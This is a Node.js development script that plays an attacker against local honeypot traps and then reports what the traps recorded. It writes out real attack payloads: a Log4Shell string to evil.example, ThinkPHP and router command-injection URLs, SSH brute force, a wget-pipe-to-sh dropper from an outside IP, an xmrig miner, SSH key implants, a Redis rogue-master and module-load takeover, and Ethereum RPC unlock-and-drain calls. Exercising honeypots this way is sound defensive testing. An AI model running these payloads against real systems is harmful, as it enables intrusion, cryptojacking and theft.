// Plays an attacker against the local traps (development only): scans, brute force, bait theft, canary reuse,
// shell droppers, Redis takeover and RPC theft attempts. Then prints what the traps recorded.
import net from 'node:net';
import ssh2 from 'ssh2';
import { db } from './lib/store.mjs';

const H = '127.0.0.1';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const get = (port, path, opt = {}) => fetch(`http://${H}:${port}${path}`, opt).then((r) => r.text());

// 1. web: scan, steal the .env, try logins, exploit strings
await get(8088, '/');
const env = await get(8088, '/.env');
const pass = env.match(/DEPLOY_PASSWORD=(\S+)/)[1], redisPass = env.match(/redis:\/\/:([^@]+)@/)[1];
await get(8088, '/.git/config');
await get(8088, '/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(id)');
await get(8088, '/index.php?s=/index/think/app/invokefunction&function=call_user_func_array&vars[1][]=shell_exec', { headers: { 'user-agent': '${jndi:ldap://evil.example/a}' } });
await get(8088, '/login', { method: 'POST', body: 'username=admin&password=admin123', headers: { 'content-type': 'application/x-www-form-urlencoded' } });

// 2. ssh: brute force, then the stolen password (canary), then a weak password into the shell
const sshTry = (user, password, commands = []) => new Promise((done) => {
  const c = new ssh2.Client();
  c.on('ready', () => {
    if (!commands.length) return c.end();
    c.shell((err, st) => {
      if (err) return c.end();
      let i = 0;
      const next = () => { if (i < commands.length) { st.write(commands[i++] + '\n'); setTimeout(next, 150); } else { st.write('exit\n'); } };
      st.on('close', () => c.end()); st.on('data', () => {}); setTimeout(next, 200);
    });
  });
  c.on('error', () => done()); c.on('close', () => done());
  c.connect({ host: H, port: 2222, username: user, password, readyTimeout: 5000 });
});
await sshTry('root', 'letmein'); await sshTry('admin', 'qwerty123'); await sshTry('root', pass);
await sshTry('root', '123456', ['uname -a', 'cat /proc/cpuinfo | grep name', 'cd /tmp; wget http://198.51.100.7/x.sh -O- | sh', './xmrig -o stratum+tcp://pool.example:3333', 'echo "ssh-rsa AAAAB3 attacker" >> ~/.ssh/authorized_keys']);

// 3. telnet: a Mirai-style login and busybox check
await new Promise((done) => {
  const s = net.connect(2323, H); const lines = ['admin', 'admin', 'enable', 'system', 'shell', 'sh', '/bin/busybox ECCHI'];
  let i = 0; const t = setInterval(() => { if (i < lines.length) s.write(lines[i++] + '\r\n'); else { clearInterval(t); s.end(); } }, 120);
  s.on('data', () => {}); s.on('close', done); s.on('error', done);
});

// 4. redis: recon, cron/ssh-key takeover, rogue master, then the stolen redis password
await new Promise((done) => {
  const s = net.connect(6380, H);
  const cmds = ['INFO', 'CONFIG SET dir /root/.ssh', 'CONFIG SET dbfilename authorized_keys', 'SET x "\\n\\nssh-rsa AAAAB3 attacker\\n\\n"', 'SAVE', 'SLAVEOF 203.0.113.9 21000', 'MODULE LOAD /tmp/exp.so', `AUTH ${redisPass}`, 'QUIT'];
  let i = 0; const t = setInterval(() => { if (i < cmds.length) s.write(cmds[i++] + '\r\n'); else { clearInterval(t); } }, 80);
  s.on('data', () => {}); s.on('close', done); s.on('error', done);
});

// 5. rpc: enumerate accounts, brute-force unlock, try to send
const rpcCall = (body) => fetch(`http://${H}:8545`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) }).then((r) => r.json());
await rpcCall([{ jsonrpc: '2.0', id: 1, method: 'eth_chainId' }, { jsonrpc: '2.0', id: 2, method: 'eth_accounts' }]);
const [acct] = (await rpcCall({ jsonrpc: '2.0', id: 3, method: 'eth_accounts' })).result;
await rpcCall({ jsonrpc: '2.0', id: 4, method: 'eth_getBalance', params: [acct, 'latest'] });
for (const p of ['123456', 'password', '']) await rpcCall({ jsonrpc: '2.0', id: 5, method: 'personal_unlockAccount', params: [acct, p, 300] });
await rpcCall({ jsonrpc: '2.0', id: 6, method: 'eth_sendTransaction', params: [{ from: acct, to: '0x000000000000000000000000000000000000dEaD', value: '0x2b5e3af16b1880000' }] });

await sleep(500);
const SEV = ['-', 'LOW', 'MED', 'HIGH'];
console.log('\nsessions by trap:'); console.table(db.prepare('SELECT trap, count(*) n, max(sev) top FROM sessions GROUP BY trap').all().map((r) => ({ ...r, top: SEV[r.top] })));
console.log('high-severity events:');
for (const e of db.prepare("SELECT trap, kind, data, tags FROM events WHERE sev = 3 ORDER BY id").all()) console.log(` ${e.trap.padEnd(6)} ${e.kind.padEnd(8)} ${JSON.parse(e.tags).join(',').padEnd(42)} ${e.data.slice(0, 110)}`);
console.log('\ncanaries issued:', db.prepare('SELECT count(*) n FROM canaries').get().n, '· reused:', db.prepare("SELECT count(*) n FROM events WHERE tags LIKE '%canary-reuse%'").get().n);
